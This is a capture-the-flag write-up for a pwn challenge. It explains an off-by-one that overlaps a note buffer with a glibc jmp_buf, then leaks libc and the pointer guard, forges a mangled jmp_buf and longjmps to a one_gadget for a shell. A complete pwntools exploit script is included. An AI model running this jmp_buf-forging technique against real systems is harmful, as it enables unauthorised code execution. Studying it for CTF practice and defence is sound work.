# tryharder

**Category:** pwn · **Target:** `nc pwn.securinets.tn 9003` · **libc:** Ubuntu GLIBC 2.39-0ubuntu8.7

## TL;DR
An off-by-one in the machine index makes note 4 alias `jmp_buf[0]`. Leak the pointer guard, forge the `jmp_buf`, and `longjmp` to a one_gadget.

## Protections
Canary, NX, full RELRO, no PIE. SHSTK and IBT are marked in the binary.

## Program
A menu with `snap`, `note`, `show`, `revert` on "machines" 0–3:

- `snap i` calls `_setjmp(jmp_buf[i])` and sets bit `i` in a bitmask
- `note i` does `read(0, notes[i], 0x40)`
- `show i` does `puts(notes[i])`
- `revert i` calls `longjmp(jmp_buf[i], i+1)`

## The bug
The check is `0 <= id <= 4`, but there are only four notes:

```
0x404040  notes[0..3]   (4 * 0x40)
0x404140  jmp_buf[0]    <- notes[4]
          (each jmp_buf is 0xc8 bytes)
```

`note 4` writes over `jmp_buf[0]`, and `show 4` reads it.

## glibc x86-64 jmp_buf
| Offset | Register | Mangled |
|---|---|---|
| 0x00 | rbx | no |
| 0x08 | rbp | yes |
| 0x10–0x28 | r12–r15 | no |
| 0x30 | rsp | yes |
| 0x38 | rip | yes |

Mangling is `rol(value ^ pointer_guard, 0x11)`.

## Exploitation
### 1. libc leak
`snap 0`, fill 40 bytes (plus a newline), `show 4`. This prints the saved `r15`, which holds `&_rtld_global` (in ld.so). The newline from `sendline` overwrites its low byte, which is `0x00` anyway. On the server, `libc = r15 - 0x256000`.

### 2. Pointer guard
`snap 0` again, fill 56 bytes, `show 4` to read the mangled RIP. The real RIP is known (`0x4013c6`, the instruction after `call _setjmp`):

```
guard = ror(mangled_rip, 0x11) ^ 0x4013c6
```

### 3. Forge and jump
`snap 0` to restore a valid buffer and set the bitmask bit, then write exactly 64 bytes:

```
rbx = 0 | rbp = mangle(0x404a00) | r12..r15 = 0 | rsp = mangle(0x404a00) | rip = mangle(libc + 0xef4ce)
```

`revert 0` calls `longjmp`, which lands on the one_gadget. It works here because `rbp` points to writable memory and the preserved registers are zeroed. CET does not stop this chain in the tested setup.

## Solver
```python
from pwn import*
context.arch="amd64"
import shutil
context.terminal = [shutil.which('kitty'), 'sh', '-c']
b="./main"
l = libc = ELF("./libc.so.6")
elf = e = context.binary = ELF(b)
DEBUG=0 # 0 remote , 1 local , 2 local + gdb
nc="nc pwn.securinets.tn 9003"
r=nc.split(" ")
if DEBUG==1:
    p=process(b)
elif DEBUG==2:
    p=gdb.debug(b,""" 
    b* 0x40153a
    c
    vmmap
    """)
else:
    p=remote(r[1],int(r[2]),ssl=False)


# Rotations used to (de)mangle jmp_buf pointers
def ror64(value: int, shift: int) -> int:
    """Rotate right a 64‑bit integer."""
    shift &= 63                     # keep shift in 0‑63
    mask = (1 << 64) - 1            # 0xFFFFFFFFFFFFFFFF
    return ((value >> shift) | (value << (64 - shift))) & mask
def rol64(value: int, shift: int) -> int:
    """Rotate left a 64‑bit integer."""
    shift &= 63                # shift mod 64
    mask = (1 << 64) - 1       # 0xFFFFFFFFFFFFFFFF
    return ((value << shift) | (value >> (64 - shift))) & mask

 
sla = p.sendlineafter
sl = p.sendline
s = p.send
r = p.recv
rl = p.recvline
ru = p.recvuntil


# Menu helpers
def snap(id):
    sla(b"> ",b"snap " + str(id).encode())


def revert(id):
    sla(b"> ",b"revert " + str(id).encode())

def show(id):
    sla(b"> ",b"show " + str(id).encode())

def note(id,txt):
    sla(b"> ",b"note " + str(id).encode())
    sla(b"note: ",txt)

# Fill jmp_buf[0], which is also notes[4] (off-by-one)
snap(0)

# Fill rbx, rbp, r12, r13, r14 so puts() runs into saved r15
note(4,b"a"*(8+8+8+8+8))

show(4)
p.recvline()


# The newline overwrote r15's low byte (0x00): put it back
leak = b"\x00" + p.recvline()[:-1]
print(leak)
leak = u64(leak.ljust(8,b"\x00"))
print(hex(leak))

# r15 = &_rtld_global; fixed distance to libc on the server
l.address = leak - 0x256000
print(hex(l.address))



# one_gadget
oneg = l.address + 0xef4ce



# Restore jmp_buf[0]; show(4) now leaks rbx (a stack address)
snap(0)


show(4)
leak = p.recvline()[:-1]
print(leak)
leak = u64(leak.ljust(8,b"\x00")) - 0x1b8
print(hex(leak))

# Stack leak above and this line are not needed by the final chain
sla(b"> ",b"snap 2 !"+p64(oneg))



# Fill the first 56 bytes so show(4) leaks the mangled RIP
p.sendline(b"note 4")
p.recvuntil(b"note: ")
p.send(b"a"*8*7)
show(4)
leak = p.recvline()[56:]
leak = leak[:-1]

leak = u64(leak.ljust(8,b"\x00"))
print(hex(leak))

# Undo glibc mangling: rol(ptr ^ guard, 0x11)
leak = ror64(leak,0x11)

# Known RIP (after call _setjmp) gives the pointer guard (named fs here)
fs = leak ^ 0x4013c6

print(hex(fs))

# Valid jmp_buf again, and bit 0 set so revert(0) is allowed
snap(0)
# Mangle the target RIP
onegm = oneg ^fs


onegm = rol64(onegm,0x11)
print("onega : " + hex(oneg))
# Writable address used as the fake RBP and RSP, mangled
bss = 0x404a00
bssm = bss ^fs
bssm = rol64(bssm,0x11)
# Forged jmp_buf: rbx=0 | rbp | r12-r15=0 | rsp | rip
note(4,p64(0)+p64(bssm)+b"\x00"*(8*4)+p64(bssm)+p64(onegm))

# longjmp -> one_gadget
revert(0)


p.interactive()
```

## Note
The `0x256000` offset depends on the memory layout of the target. It matches the challenge server; on a different kernel, take the libc base from the process maps instead.
